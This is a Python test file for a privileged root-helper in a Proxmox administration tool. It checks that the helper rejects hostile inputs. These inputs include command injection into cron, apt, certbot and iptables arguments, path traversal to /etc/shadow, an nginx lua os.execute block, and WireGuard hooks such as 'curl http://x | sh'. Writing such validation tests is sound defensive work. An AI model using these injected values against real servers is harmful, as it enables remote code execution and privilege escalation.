#!/usr/bin/python3
"""Tests for helpers/root-helper.py.

    python3 tests/root-helper.test.py

Runs the helper against a temporary fake root (FLOPPYOPS_ROOT_HELPER_TEST_ROOT).
All tools are stub scripts that record their argv; nothing on the real system
is touched. Run as root to also check owner/group of written files.
"""

import importlib.machinery
import importlib.util
import json
import os
import re
import shutil
import stat
import subprocess
import sys
import tempfile

REPO = os.path.dirname(os.path.dirname(os.path.realpath(__file__)))
HELPER = os.path.join(REPO, 'helpers', 'root-helper.py')
IS_ROOT = os.geteuid() == 0

PASS = 0
FAIL = 0


def ok(cond, name, detail=''):
    global PASS, FAIL
    if cond:
        PASS += 1
        print('  ok    ' + name)
    else:
        FAIL += 1
        print('  FAIL  ' + name)
        if detail:
            for line in str(detail).splitlines()[:8]:
                print('        ' + line)


STUB = r'''#!/usr/bin/python3
import json, os, sys
root = os.environ.get('FLOPPYOPS_ROOT_HELPER_TEST_ROOT', '')
name = os.path.basename(sys.argv[0])
data = ''
if not sys.stdin.isatty():
    try:
        data = sys.stdin.read()
    except Exception:
        data = ''
extra = {}
for i, a in enumerate(sys.argv):
    if a == 'preshared-key' and i + 1 < len(sys.argv):
        try:
            extra['psk_file'] = open(sys.argv[i + 1]).read()
            extra['psk_mode'] = oct(os.stat(sys.argv[i + 1]).st_mode & 0o777)
        except OSError as e:
            extra['psk_file'] = 'ERR ' + str(e)
with open(os.path.join(root, 'calls.log'), 'a') as fh:
    fh.write(json.dumps({'argv': [name] + sys.argv[1:], 'env': {k: os.environ.get(k) for k in ('PATH', 'LC_ALL', 'DEBIAN_FRONTEND', 'SUDO_USER')}, **extra}) + '\n')
key = name + ('_' + sys.argv[1] if len(sys.argv) > 1 else '')
for cand in (key, name):
    p = os.path.join(root, 'stub-out', cand)
    if os.path.exists(p):
        sys.stdout.write(open(p).read())
        break
rc = 0
for cand in (key, name):
    p = os.path.join(root, 'stub-rc', cand)
    if os.path.exists(p):
        rc = int(open(p).read().strip() or 0)
        break
sys.exit(rc)
'''

BINS = ['apt-get', 'certbot', 'fail2ban-client', 'iptables', 'journalctl', 'nginx', 'pct', 'pvesh',
        'sysctl', 'systemctl', 'wg', 'zfs', 'zpool']


class Root:
    def __init__(self):
        self.dir = tempfile.mkdtemp(prefix='floppyops-rh-test.')
        for d in ['bin', 'stub-out', 'stub-rc', 'etc/cron.d', 'etc/cron.daily', 'etc/cron.hourly',
                  'etc/apt/sources.list.d', 'etc/nginx/sites-available', 'etc/nginx/sites-enabled',
                  'etc/letsencrypt', 'etc/wireguard', 'etc/pve/lxc', 'etc/pve/qemu-server', 'etc/network',
                  'etc/floppyops-lite', 'usr/local/sbin', 'var/log']:
            os.makedirs(self.p('/' + d), exist_ok=True)
        for b in BINS:
            path = self.p('/bin/' + b)
            with open(path, 'w') as fh:
                fh.write(STUB)
            os.chmod(path, 0o755)

    def p(self, path):
        return self.dir + path

    def write(self, path, content, mode=0o644):
        full = self.p(path)
        os.makedirs(os.path.dirname(full), exist_ok=True)
        with open(full, 'w') as fh:
            fh.write(content)
        os.chmod(full, mode)

    def read(self, path):
        with open(self.p(path)) as fh:
            return fh.read()

    def exists(self, path):
        return os.path.lexists(self.p(path))

    def stub(self, key, out=None, rc=None):
        if out is not None:
            with open(self.p('/stub-out/' + key), 'w') as fh:
                fh.write(out)
        if rc is not None:
            with open(self.p('/stub-rc/' + key), 'w') as fh:
                fh.write(str(rc))

    def clear_stubs(self):
        for d in ('stub-out', 'stub-rc'):
            for f in os.listdir(self.p('/' + d)):
                os.unlink(self.p('/' + d + '/' + f))

    def calls(self):
        path = self.p('/calls.log')
        if not os.path.exists(path):
            return []
        with open(path) as fh:
            out = [json.loads(l) for l in fh if l.strip()]
        os.unlink(path)
        return out

    def cleanup(self):
        shutil.rmtree(self.dir, ignore_errors=True)


R = None


def h(*args, stdin=None, env=None):
    e = {'PATH': '/usr/bin:/bin', 'FLOPPYOPS_ROOT_HELPER_TEST_ROOT': R.dir}
    if env:
        e.update(env)
    proc = subprocess.run([sys.executable, '-I', HELPER] + list(args), input=(stdin or '').encode(),
                          stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=e)
    return proc.returncode, proc.stdout.decode(), proc.stderr.decode()


def rejected(name, *args, stdin=None, expect=None):
    R.calls()
    rc, out, err = h(*args, stdin=stdin)
    calls = R.calls()
    good = rc == 2 and 'root-helper:' in err and not calls
    if expect is not None:
        good = good and expect in err
    ok(good, 'abgelehnt: ' + name, 'rc=%s err=%s calls=%s' % (rc, err.strip(), calls))


def argv_of(calls):
    return [c['argv'] for c in calls]


def mode_of(path):
    return stat.S_IMODE(os.lstat(R.p(path)).st_mode)


def owner_of(path):
    st = os.lstat(R.p(path))
    return st.st_uid, st.st_gid


def load_module():
    loader = importlib.machinery.SourceFileLoader('root_helper', HELPER)
    spec = importlib.util.spec_from_loader('root_helper', loader)
    mod = importlib.util.module_from_spec(spec)
    loader.exec_module(mod)
    return mod


# ══════════════════════════════════════════════════════════
def t_general():
    print('Allgemein')
    rejected('unbekanntes Verb', 'rm-rf', '/')
    rejected('ohne Verb')  # no args at all
    rejected('Steuerzeichen im Argument', 'nginx-site-read', 'a\nb')
    rejected('Tab im Argument', 'f2b-status', 'ss\thd')
    rejected('zu langes Argument', 'f2b-status', 'a' * 5000)
    rejected('falsche Anzahl', 'nginx-test', 'extra')
    # Test override ignored when started through sudo.
    R.write('/etc/nginx/sites-available/rh-probe-site', 'server {}\n')
    rc, out, _ = h('nginx-site-read', 'rh-probe-site')
    ok(rc == 0 and out == 'server {}\n', 'Test-Root wirkt ohne sudo')
    rc, out, err = h('nginx-site-read', 'rh-probe-site', env={'SUDO_USER': 'www-data'})
    ok(rc == 1 and out == '', 'Test-Root wird mit SUDO_USER ignoriert', err)
    rc, out, err = h('nginx-site-read', 'rh-probe-site', env={'SUDO_COMMAND': '/x'})
    ok(rc == 1, 'Test-Root wird mit SUDO_COMMAND ignoriert', err)
    os.unlink(R.p('/etc/nginx/sites-available/rh-probe-site'))
    rejected('stdin zu groß', 'nginx-site-write', 'big', stdin='#' * (1024 * 1024 + 10), expect='zu groß')


def t_cron():
    print('Cron')
    R.write('/usr/local/sbin/floppyops-lite-update', '#!/bin/sh\n', 0o755)
    R.write('/etc/cron.daily/floppyops-lite-app-update', 'old\n')
    rc, out, err = h('cron-set', 'app', '4', '0')
    content = R.read('/etc/cron.d/floppyops-lite-app-update') if rc == 0 else ''
    ok(rc == 0 and content == '# FloppyOps Lite App Auto-Update (signed releases only)\n'
       '0 4 * * * root /usr/local/sbin/floppyops-lite-update --cron > /var/log/floppyops-lite-app-update.log 2>&1\n',
       'cron-set app: exakte Zeile', content + err)
    ok(rc == 0 and mode_of('/etc/cron.d/floppyops-lite-app-update') == 0o644, 'cron-set app: Modus 0644')
    if IS_ROOT:
        ok(owner_of('/etc/cron.d/floppyops-lite-app-update') == (0, 0), 'cron-set app: root:root')
    ok(not R.exists('/etc/cron.daily/floppyops-lite-app-update'), 'cron-set app: altes cron.daily entfernt')
    rc, out, err = h('cron-set', 'system', '23', '7')
    content = R.read('/etc/cron.d/floppyops-lite-update') if rc == 0 else ''
    ok(content == '# FloppyOps Lite Auto-Update\n0 23 * * 7 root apt-get update -qq && '
       'DEBIAN_FRONTEND=noninteractive apt-get dist-upgrade -y -qq && apt-get autoremove -y -qq > '
       '/var/log/floppyops-lite-update.log 2>&1\n', 'cron-set system: exakte Zeile', content + err)
    rc, _, _ = h('cron-remove', 'system')
    ok(rc == 0 and not R.exists('/etc/cron.d/floppyops-lite-update'), 'cron-remove system')
    rejected('Stunde 24', 'cron-set', 'app', '24', '0')
    rejected('Wochentag 8', 'cron-set', 'app', '4', '8')
    rejected('negative Stunde', 'cron-set', 'app', '-1', '0')
    rejected('Stunde mit Leerzeichen/Befehl', 'cron-set', 'app', '4 root id', '0')
    rejected('fremde Cron-Art', 'cron-set', '../../etc/cron.d/x', '1', '1')
    rejected('Dateipfad als Art', 'cron-remove', '/etc/cron.d/evil')
    os.unlink(R.p('/usr/local/sbin/floppyops-lite-update'))
    rejected('app ohne Updater', 'cron-set', 'app', '4', '0', expect='Updater')


def t_apt():
    print('apt')
    R.calls()
    rc, _, _ = h('apt-update', 'quiet')
    calls = R.calls()
    ok(rc == 0 and argv_of(calls) == [['apt-get', 'update', '-qq']], 'apt-update quiet', calls)
    ok(calls and calls[0]['env']['LC_ALL'] == 'C' and calls[0]['env']['PATH'] == '/usr/sbin:/usr/bin:/sbin:/bin',
       'saubere Umgebung (PATH, LC_ALL)', calls)
    h('apt-dist-upgrade')
    h('apt-autoremove')
    calls = R.calls()
    ok(argv_of(calls) == [['apt-get', 'dist-upgrade', '-y'], ['apt-get', 'autoremove', '-y']],
       'apt-dist-upgrade / apt-autoremove feste Argumente', calls)
    R.stub('apt-get', rc=100)
    rc, _, _ = h('apt-dist-upgrade')
    ok(rc == 100, 'Exit-Code des Werkzeugs wird durchgereicht')
    R.clear_stubs()
    R.calls()
    h('apt-install', 'certbot-nginx')
    ok(argv_of(R.calls()) == [['apt-get', 'install', '-y', 'certbot', 'python3-certbot-nginx']], 'apt-install certbot-nginx')
    rejected('apt-update mit -o', 'apt-update', '-o')
    rejected('dist-upgrade mit Option', 'apt-dist-upgrade', '-o', 'DPkg::Pre-Invoke=id')
    rejected('beliebiges Paket', 'apt-install', 'netcat')
    # repos
    R.write('/etc/apt/sources.list.d/pve-enterprise.list', 'deb https://enterprise.proxmox.com/debian/pve bookworm pve-enterprise\n')
    rc, _, err = h('apt-repo-toggle', 'pve-enterprise.list', 'off')
    ok(rc == 0 and R.read('/etc/apt/sources.list.d/pve-enterprise.list').startswith('# deb https://enterprise'), 'apt-repo-toggle .list off', err)
    h('apt-repo-toggle', 'pve-enterprise.list', 'on')
    ok(R.read('/etc/apt/sources.list.d/pve-enterprise.list').startswith('deb https://enterprise'), 'apt-repo-toggle .list on')
    R.write('/etc/apt/sources.list.d/pve-enterprise.sources', 'Types: deb\nURIs: https://enterprise.proxmox.com/debian/pve\nSuites: trixie\nComponents: pve-enterprise\n')
    h('apt-repo-toggle', 'pve-enterprise.sources', 'off')
    ok(R.read('/etc/apt/sources.list.d/pve-enterprise.sources').startswith('Enabled: no\nTypes: deb\n'), 'apt-repo-toggle .sources off')
    rc, out, _ = h('apt-repo-create', 'pve-no-subscription', 'bookworm')
    ok(rc == 0 and R.read('/etc/apt/sources.list.d/pve-no-subscription.list') == 'deb http://download.proxmox.com/debian/pve bookworm pve-no-subscription\n', 'apt-repo-create (.list)')
    rc, out, _ = h('apt-repo-create', 'pve-enterprise', 'trixie')
    ok(rc == 0 and 'Components: pve-enterprise' in R.read('/etc/apt/sources.list.d/pve-enterprise.sources'), 'apt-repo-create (deb822)')
    rc, _, _ = h('apt-repo-nosub', 'trixie')
    ok(rc == 0 and 'Components: pve-no-subscription' in R.read('/etc/apt/sources.list.d/proxmox.sources'), 'apt-repo-nosub trixie')
    R.write('/etc/apt/sources.list.d/ceph.sources', 'Types: deb\nURIs: https://enterprise.proxmox.com/debian/ceph-squid\nSuites: trixie\nComponents: enterprise\n')
    rc, _, err = h('apt-repo-ceph-nosub', 'ceph.sources', 'trixie')
    ok(rc == 0 and 'URIs: http://download.proxmox.com/debian/ceph-squid\n' in R.read('/etc/apt/sources.list.d/ceph.sources'), 'apt-repo-ceph-nosub', err)
    rejected('Repo-Datei mit ../', 'apt-repo-toggle', '../../sudoers.d/x.list', 'on')
    rejected('Repo-Datei mit /', 'apt-repo-toggle', 'a/b.list', 'on')
    rejected('Repo-Datei ohne .list/.sources', 'apt-repo-toggle', 'pve-enterprise.sh', 'on')
    rejected('fremde Komponente', 'apt-repo-create', 'main contrib', 'bookworm')
    rejected('Codename mit Leerzeichen', 'apt-repo-create', 'pve-enterprise', 'bookworm main')
    rejected('Codename mit Zeilenumbruch', 'apt-repo-nosub', 'trixie\ndeb http://evil/ x y')


def t_nginx():
    print('nginx')
    site = 'server {\n    listen 80;\n    server_name example.com;\n    location / { proxy_pass http://10.0.0.5:80; }\n}\n'
    rc, out, err = h('nginx-site-write', 'example.com', stdin=site)
    ok(rc == 0 and R.read('/etc/nginx/sites-available/example.com') == site, 'nginx-site-write neue Site', err)
    ok(mode_of('/etc/nginx/sites-available/example.com') == 0o644, 'nginx-site-write Modus 0644')
    if IS_ROOT:
        ok(owner_of('/etc/nginx/sites-available/example.com') == (0, 0), 'nginx-site-write root:root')
    rc, _, _ = h('nginx-site-enable', 'example.com')
    link = R.p('/etc/nginx/sites-enabled/example.com')
    ok(rc == 0 and os.path.islink(link) and os.readlink(link) == R.p('/etc/nginx/sites-available/example.com'), 'nginx-site-enable Symlink')
    certbot_site = ('server {\n    listen 443 ssl;\n    server_name example.com;\n'
                    '    ssl_certificate /etc/letsencrypt/live/example.com/fullchain.pem;\n'
                    '    ssl_certificate_key /etc/letsencrypt/live/example.com/privkey.pem;\n'
                    '    include /etc/letsencrypt/options-ssl-nginx.conf;\n'
                    '    access_log /var/log/nginx/example.access.log combined buffer=32k;\n'
                    '    error_log /var/log/nginx/example.error.log warn;\n'
                    '    location / { proxy_pass http://10.0.0.5; }\n}\n')
    rc, _, err = h('nginx-site-write', 'example.com', stdin=certbot_site)
    ok(rc == 0, 'nginx-site-write mit SSL/Logs/include erlaubt', err)
    bad = {
        'load_module': 'load_module /tmp/x.so;\n',
        'error_log nach /etc': 'server { error_log /etc/cron.d/x; }\n',
        'access_log mit ../': 'server { access_log /var/log/nginx/../../../etc/cron.d/x; }\n',
        'access_log Format-Parameter': 'server { access_log /var/log/nginx/a.log evilfmt; }\n',
        'include beliebig': 'server { include /etc/shadow; }\n',
        'include Glob': 'server { include /etc/nginx/snippets/*.conf; }\n',
        'log_format': 'log_format x "$request";\n',
        'lua': 'server { content_by_lua_block { os.execute("id") } }\n',
        'client_body_temp_path': 'server { client_body_temp_path /root; }\n',
        'ssl_certificate engine:': 'server { ssl_certificate_key engine:pkcs11:x; }\n',
        'unbalancierte Quotes': 'server { return 200 "x; }\n',
        'NUL-Byte': 'server {}\0\n',
    }
    for name, content in bad.items():
        before = R.read('/etc/nginx/sites-available/example.com')
        rejected('nginx: ' + name, 'nginx-site-write', 'example.com', stdin=content)
        ok(R.read('/etc/nginx/sites-available/example.com') == before, 'nginx: Datei unverändert nach ' + name)
    rejected('Site-Name mit ../', 'nginx-site-write', '../sites-enabled/x', stdin='server {}\n')
    rejected('Site-Name mit /', 'nginx-site-write', 'a/b', stdin='server {}\n')
    rejected('Site-Name ..', 'nginx-site-delete', '..')
    rejected('Site-Name mit führendem -', 'nginx-site-write', '-x', stdin='server {}\n')
    # panel vhost protection
    R.write('/etc/nginx/sites-available/panel', 'server {\n    root /var/www/server-admin;\n    include snippets/floppyops-lite-deny.conf;\n}\n')
    rejected('Panel-vHost überschreiben', 'nginx-site-write', 'panel', stdin='server {}\n', expect='Panel')
    rejected('Panel-vHost (Name server-admin)', 'nginx-site-write', 'server-admin', stdin='server {}\n')
    rejected('Panel-vHost löschen', 'nginx-site-delete', 'panel')
    R.write('/etc/floppyops-lite/install-dir', '/opt/lite\n')
    R.write('/etc/nginx/sites-available/custom-root', 'server {\n    root /opt/lite;\n}\n')
    rejected('Panel-vHost (install-dir als root)', 'nginx-site-write', 'custom-root', stdin='server {}\n')
    # symlink target protection
    os.symlink('/etc/shadow', R.p('/etc/nginx/sites-available/evil-link'))
    rejected('Ziel ist Symlink', 'nginx-site-write', 'evil-link', stdin='server {}\n')
    os.symlink('/etc/shadow', R.p('/etc/nginx/sites-enabled/shadow'))
    rc, out, _ = h('nginx-site-read', 'shadow')
    ok(rc == 1 and out == '', 'nginx-site-read folgt keinem Symlink aus sites-available heraus')
    # test / reload
    R.stub('nginx', out='nginx: the configuration file /etc/nginx/nginx.conf syntax is ok\n'
           'nginx: configuration file /etc/nginx/nginx.conf test is successful\n')
    R.calls()
    rc, out, _ = h('nginx-test')
    h('nginx-reload')
    h('nginx-start')
    ok(rc == 0 and 'successful' in out and argv_of(R.calls()) == [['nginx', '-t'], ['systemctl', 'reload', 'nginx'], ['systemctl', 'start', 'nginx']],
       'nginx-test / reload / start')
    # delete
    rc, out, _ = h('nginx-site-delete', 'example.com')
    ok(rc == 0 and json.loads(out)['remaining'] == [] and not R.exists('/etc/nginx/sites-available/example.com')
       and not R.exists('/etc/nginx/sites-enabled/example.com'), 'nginx-site-delete entfernt beide Dateien')
    # panel public toggle
    panel = ('server {\n    listen 443 ssl;\n    server_name panel.example.com;\n    root /var/www/server-admin;\n'
             '    index index.php;\n\n    allow 127.0.0.1;\n    allow 10.10.20.0/24;\n    deny all;\n\n'
             '    location / { try_files $uri /index.php; }\n}\n')
    R.write('/etc/nginx/sites-available/server-admin-ssl', panel)
    os.symlink(R.p('/etc/nginx/sites-available/server-admin-ssl'), R.p('/etc/nginx/sites-enabled/server-admin-ssl'))
    rc, out, err = h('panel-public', 'on')
    new = R.read('/etc/nginx/sites-available/server-admin-ssl')
    ok(rc == 0 and 'deny all' not in new and json.loads(out)['changed'], 'panel-public on entfernt allow/deny', out + err)
    rc, out, err = h('panel-public', 'off')
    new = R.read('/etc/nginx/sites-available/server-admin-ssl')
    ok(rc == 0 and '    deny all;\n' in new and new.index('index index.php') < new.index('deny all'), 'panel-public off setzt Whitelist', out + err)
    R.stub('nginx', out='nginx: [emerg] broken\n', rc=1)
    before = R.read('/etc/nginx/sites-available/server-admin-ssl')
    rc, out, _ = h('panel-public', 'on')
    ok(rc == 1 and R.read('/etc/nginx/sites-available/server-admin-ssl') == before, 'panel-public: Rücknahme bei nginx -t-Fehler')
    R.clear_stubs()
    rejected('panel-public mit fremdem Wert', 'panel-public', 'maybe')


def t_certbot():
    print('certbot')
    R.calls()
    rc, _, err = h('certbot-certonly', 'nginx', 'example.com', 'keep', 'example.com', 'www.example.com')
    ok(rc == 0 and argv_of(R.calls()) == [['certbot', 'certonly', '--nginx', '--cert-name', 'example.com', '-d', 'example.com',
                                          '-d', 'www.example.com', '--non-interactive', '--agree-tos',
                                          '--register-unsafely-without-email', '--keep-until-expiring']], 'certonly nginx', err)
    rc, _, err = h('certbot-certonly', 'dns', 'example.com', 'force', 'example.com', '*.example.com')
    calls = argv_of(R.calls())
    ok(rc == 0 and calls and calls[0][:7] == ['certbot', 'certonly', '--dns-cloudflare', '--dns-cloudflare-credentials',
                                            R.p('/etc/letsencrypt/cloudflare-example.com.ini'),
                                            '--dns-cloudflare-propagation-seconds', '30']
       and '*.example.com' in calls[0] and calls[0][-1] == '--force-renewal', 'certonly dns-cloudflare mit Wildcard', calls)
    h('certbot-renew', 'example.com', 'force')
    h('certbot-nginx', 'example.com')
    h('certbot-delete', 'old.example.com-0001')
    h('certbot-certificates', 'example.com')
    h('certbot-plugins')
    ok(argv_of(R.calls()) == [
        ['certbot', 'renew', '--cert-name', 'example.com', '--force-renewal', '--no-random-sleep-on-renew'],
        ['certbot', '--nginx', '--cert-name', 'example.com', '-d', 'example.com', '--non-interactive', '--agree-tos', '--register-unsafely-without-email'],
        ['certbot', 'delete', '--cert-name', 'old.example.com-0001', '--non-interactive'],
        ['certbot', 'certificates', '--cert-name', 'example.com'],
        ['certbot', 'plugins']], 'renew / --nginx / delete / certificates / plugins')
    rejected('certbot --deploy-hook als Domain', 'certbot-certonly', 'nginx', 'example.com', 'keep', '--deploy-hook=id')
    rejected('certbot Domain mit führendem -', 'certbot-certonly', 'nginx', 'example.com', 'keep', '-dexample.com')
    rejected('certbot Wildcard als Hauptdomain', 'certbot-certonly', 'dns', '*.example.com', 'keep', 'a.example.com')
    rejected('certbot Methode manual', 'certbot-certonly', 'manual', 'example.com', 'keep', 'example.com')
    rejected('renew mit Hook-Option', 'certbot-renew', 'example.com', '--pre-hook')
    rejected('cert-name mit /', 'certbot-delete', '../../x')
    rejected('cert-name mit Option', 'certbot-certificates', '--config-dir=/tmp')
    rc, out, err = h('cf-cred-write', 'example.com', stdin='A' * 40 + '\n')
    ok(rc == 0 and R.read('/etc/letsencrypt/cloudflare-example.com.ini') == 'dns_cloudflare_api_token = ' + 'A' * 40 + '\n'
       and mode_of('/etc/letsencrypt/cloudflare-example.com.ini') == 0o600, 'cf-cred-write 0600', err)
    rejected('CF-Token mit Zeilenumbruch', 'cf-cred-write', 'example.com', stdin='A' * 30 + '\ndns_x = 1\n')
    rejected('CF-Token zu kurz', 'cf-cred-write', 'example.com', stdin='short')
    rejected('CF-Datei mit ../', 'cf-cred-delete', '../../shadow')
    rc, _, _ = h('cf-cred-delete', 'example.com')
    ok(rc == 0 and not R.exists('/etc/letsencrypt/cloudflare-example.com.ini'), 'cf-cred-delete')
    R.stub('certbot', out='', rc=0)


def t_sysconf():
    print('sysctl / interfaces / NAT')
    R.write('/etc/sysctl.conf', '# comment\n#net.ipv4.ip_forward=0\n')
    rc, out, err = h('sysctl-conf', 'ipv4_fwd')
    res = json.loads(out) if rc == 0 else {}
    ok(rc == 0 and R.read('/etc/sysctl.conf') == '# comment\nnet.ipv4.ip_forward=1\n' and res.get('changed')
       and res.get('backup', '').startswith('/etc/sysctl.conf.bak-') and R.exists(res['backup']), 'sysctl-conf mit Backup', out + err)
    rc, out, _ = h('sysctl-conf', 'ipv4_fwd')
    ok(rc == 0 and json.loads(out)['changed'] is False, 'sysctl-conf unverändert')
    h('sysctl-conf', 'ndp_proxy')
    ok(R.read('/etc/sysctl.conf').endswith('net.ipv6.conf.all.proxy_ndp=1\n'), 'sysctl-conf hängt neue Zeile an')
    R.calls()
    h('sysctl-runtime', 'ipv6_fwd')
    ok(argv_of(R.calls()) == [['sysctl', '-w', 'net.ipv6.conf.all.forwarding=1']], 'sysctl-runtime')
    rejected('sysctl beliebiger Schlüssel', 'sysctl-conf', 'kernel.core_pattern')
    rejected('sysctl-runtime mit Wert', 'sysctl-runtime', 'net.ipv4.ip_forward=1')
    ifs = 'auto lo\niface lo inet loopback\n\nauto vmbr1\niface vmbr1 inet static\n\taddress 10.10.10.1/24\n\tbridge-ports none\n\nauto vmbr2\n'
    R.write('/etc/network/interfaces', ifs)
    rc, out, err = h('interfaces-nat', 'vmbr1', '10.10.10.0/24', 'vmbr0')
    new = R.read('/etc/network/interfaces')
    ok(rc == 0 and '\tpost-up iptables -t nat -A POSTROUTING -s 10.10.10.0/24 -o vmbr0 -j MASQUERADE\n' in new
       and new.index('post-up') < new.index('auto vmbr2'), 'interfaces-nat fügt post-up/post-down ein', new + err)
    rejected('interfaces-nat Bridge mit Zeilenumbruch', 'interfaces-nat', 'vmbr1\n\tpost-up id', '10.0.0.0/24', 'vmbr0')
    rejected('interfaces-nat Interface mit Leerzeichen', 'interfaces-nat', 'vmbr1', '10.0.0.0/24', 'vmbr0 ; id')
    rejected('interfaces-nat Subnetz ungültig', 'interfaces-nat', 'vmbr1', '10.0.0.0/24 -j ACCEPT', 'vmbr0')
    rejected('interfaces-nat fehlende Bridge', 'interfaces-nat', 'vmbr9', '10.0.0.0/24', 'vmbr0', expect='nicht gefunden')
    R.calls()
    R.stub('iptables', rc=1)
    h('nat-masq', '10.10.10.0/24', 'vmbr0')
    ok(argv_of(R.calls()) == [['iptables', '-t', 'nat', '-C', 'POSTROUTING', '-s', '10.10.10.0/24', '-o', 'vmbr0', '-j', 'MASQUERADE'],
                              ['iptables', '-t', 'nat', '-A', 'POSTROUTING', '-s', '10.10.10.0/24', '-o', 'vmbr0', '-j', 'MASQUERADE']],
       'nat-masq: -C, dann -A')
    R.clear_stubs()
    rejected('nat-masq --modprobe', 'nat-masq', '--modprobe=/tmp/x', 'vmbr0')
    rc, out, _ = h('sysconf-read', 'sysctl')
    ok(rc == 0 and 'ip_forward=1' in out, 'sysconf-read sysctl')
    rejected('sysconf-read beliebige Datei', 'sysconf-read', '/etc/shadow')


WG_KEY = 'A' * 43 + '='
WG_KEY2 = 'B' * 43 + '='


def t_wireguard():
    print('WireGuard')
    conf = ('[Interface]\nPrivateKey = %s\nAddress = 10.8.0.1/24\nListenPort = 51820\n'
            'PostUp = iptables -t nat -A POSTROUTING -s 10.8.0.0/24 -o vmbr0 -j MASQUERADE; sysctl -w net.ipv4.ip_forward=1\n'
            'PostDown = iptables -t nat -D POSTROUTING -s 10.8.0.0/24 -o vmbr0 -j MASQUERADE\n\n'
            '[Peer]\nPublicKey = %s\nAllowedIPs = 10.8.0.2/32\n' % (WG_KEY, WG_KEY2))
    rc, out, err = h('wg-write', 'wg0', 'new', stdin=conf)
    ok(rc == 0 and R.read('/etc/wireguard/wg0.conf') == conf and mode_of('/etc/wireguard/wg0.conf') == 0o640, 'wg-write neu, 0640', err)
    if IS_ROOT:
        import grp
        ok(owner_of('/etc/wireguard/wg0.conf') == (0, grp.getgrnam('www-data').gr_gid), 'wg-write root:www-data')
    rejected('wg-write new auf bestehendes Interface', 'wg-write', 'wg0', 'new', stdin=conf, expect='existiert')
    for name, line in {
        'PostUp bash': 'PostUp = /bin/bash -c id',
        'PostUp mit Semikolon-Befehl': 'PostUp = sysctl -w net.ipv4.ip_forward=1; curl http://x | sh',
        'PreUp eingerückt, klein': '  preup = touch /root/x',
        'PostDown $()': 'PostDown = ip route add $(id) dev wg0',
        'PostUp ../': 'PostUp = echo 1 > /proc/sys/net/ipv4/../../../../etc/x',
    }.items():
        rejected('wg: ' + name, 'wg-write', 'wg1', stdin='[Interface]\nPrivateKey = %s\n%s\n' % (WG_KEY, line))
    ok(not R.exists('/etc/wireguard/wg1.conf'), 'wg: nichts geschrieben bei Ablehnung')
    # hook line already on disk (written by root) may stay when peers are added
    R.write('/etc/wireguard/wg5.conf', '[Interface]\nPrivateKey = %s\nPostUp = /usr/local/bin/custom.sh\n' % WG_KEY, 0o640)
    rc, _, err = h('wg-write', 'wg5', stdin='[Interface]\nPrivateKey = %s\nPostUp = /usr/local/bin/custom.sh\n\n[Peer]\nPublicKey = %s\n' % (WG_KEY, WG_KEY2))
    ok(rc == 0, 'wg: unveränderte Hook-Zeile vom Datenträger bleibt erlaubt', err)
    rejected('wg: geänderte fremde Hook-Zeile', 'wg-write', 'wg5', stdin='[Interface]\nPostUp = /usr/local/bin/custom.sh; id\n')
    rejected('wg Interface mit ../', 'wg-write', '../x', stdin='[Interface]\n')
    rejected('wg Interface mit /', 'wg-delete', 'a/b')
    rejected('wg Interface zu lang', 'wg-service', 'start', 'wg0123456789abcdef')
    R.calls()
    h('wg-service', 'restart', 'wg0')
    h('wg-dump')
    h('wg-log', 'wg0', '50')
    ok(argv_of(R.calls()) == [['systemctl', 'restart', 'wg-quick@wg0'], ['wg', 'show', 'all', 'dump'],
                              ['journalctl', '-u', 'wg-quick@wg0', '--no-pager', '-n', '50']], 'wg-service / wg-dump / wg-log')
    rejected('wg-service mask', 'wg-service', 'mask', 'wg0')
    rejected('wg-log 100000 Zeilen', 'wg-log', 'wg0', '100000')
    rc, _, err = h('wg-peer-add', 'wg0', WG_KEY2, '10.8.0.3/32, fd00::3/128', '25', stdin=WG_KEY + '\n')
    calls = R.calls()
    argv = calls[0]['argv'] if calls else []
    ok(rc == 0 and argv[:7] == ['wg', 'set', 'wg0', 'peer', WG_KEY2, 'allowed-ips', '10.8.0.3/32, fd00::3/128']
       and argv[7] == 'preshared-key' and argv[-2:] == ['persistent-keepalive', '25']
       and calls[0].get('psk_file', '').strip() == WG_KEY and calls[0].get('psk_mode') == '0o600', 'wg-peer-add mit PSK über stdin', calls)
    ok(not os.path.exists(argv[8]) if len(argv) > 8 else False, 'wg-peer-add: PSK-Datei danach gelöscht')
    h('wg-peer-remove', 'wg0', WG_KEY2)
    ok(argv_of(R.calls()) == [['wg', 'set', 'wg0', 'peer', WG_KEY2, 'remove']], 'wg-peer-remove')
    rejected('wg set mit Option statt Key', 'wg-peer-add', 'wg0', '--private-key', '10.0.0.1/32', '0')
    rejected('wg set AllowedIPs ungültig', 'wg-peer-add', 'wg0', WG_KEY2, '10.0.0.1/32 private-key /etc/shadow', '0')
    rejected('wg PSK ungültig', 'wg-peer-add', 'wg0', WG_KEY2, '10.0.0.1/32', '0', stdin='/etc/shadow')
    rc, _, _ = h('wg-delete', 'wg5')
    ok(rc == 0 and not R.exists('/etc/wireguard/wg5.conf'), 'wg-delete')


def t_pve():
    print('PVE')
    R.calls()
    h('pvesh-get', '/nodes/pve1/lxc')
    h('pvesh-get', '/cluster/nextid', 'text')
    h('pvesh-get', '/nodes/pve1/qemu/101/firewall/rules')
    calls = argv_of(R.calls())
    ok(calls == [['pvesh', 'get', '/nodes/pve1/lxc', '--output-format', 'json'], ['pvesh', 'get', '/cluster/nextid'],
                 ['pvesh', 'get', '/nodes/pve1/qemu/101/firewall/rules', '--output-format', 'json']], 'pvesh-get', calls)
    h('pvesh-create', '/nodes/pve1/firewall/rules', '--action', 'ACCEPT', '--type', 'in', '--proto', 'udp', '--dport', '51820',
      '--enable', '1', '--comment', 'WireGuard wg0 (auto-added by FloppyOps)')
    h('pvesh-create', '/nodes/pve1/lxc/100/clone', '--newid', '105', '--hostname', 'web2', '--full', '1', '--storage', 'local-zfs',
      '--description', 'Clone von web', '--snapname', 'clone-temp-1733300000')
    h('pvesh-set', '/nodes/pve1/lxc/100/config', '--cores', '2', '--memory', '2048', '--delete', 'net0', '--delete', 'net1')
    h('pvesh-delete', '/cluster/firewall/rules/3')
    h('pvesh-create', '/nodes/pve1/qemu/101/status/reboot')
    calls = argv_of(R.calls())
    ok(len(calls) == 5 and calls[0][:3] == ['pvesh', 'create', '/nodes/pve1/firewall/rules'] and calls[2][-4:] == ['--delete', 'net0', '--delete', 'net1']
       and calls[3] == ['pvesh', 'delete', '/cluster/firewall/rules/3'], 'pvesh create/set/delete erlaubte Pfade', calls)
    rejected('pvesh /access/users', 'pvesh-create', '/access/users', '--userid', 'x@pam')
